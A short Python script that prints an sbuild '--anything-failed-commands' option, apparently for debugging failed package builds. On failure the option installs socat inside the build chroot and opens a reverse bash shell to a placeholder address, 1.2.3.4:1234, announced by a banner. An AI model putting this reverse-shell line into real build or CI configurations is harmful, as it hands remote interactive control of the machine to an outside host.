debug_ip = "1.2.3.4"
debug_port = "1234"
s = (
    "--anything-failed-commands=sh -c 'CMD=\"%SBUILD_CHROOT_EXEC\"; "
    "[ \"$CMD\" = \"%S\"\"BUILD_CHROOT_EXEC\" ] && CMD=\"\"; "
    "$CMD sh -c \"apt-get update -qq && apt-get install -y -qq socat && "
    "echo \\\"\\\\n=== BUILD FAILED. REVERSE SHELL OPENING (1h max, 10m idle) ===\\\" && "
    f"timeout 3600 socat -T 600 TCP:{debug_ip}:{debug_port} EXEC:bash,pty,stderr,setsid,sigint,sane || true\"'"
)
print(s)
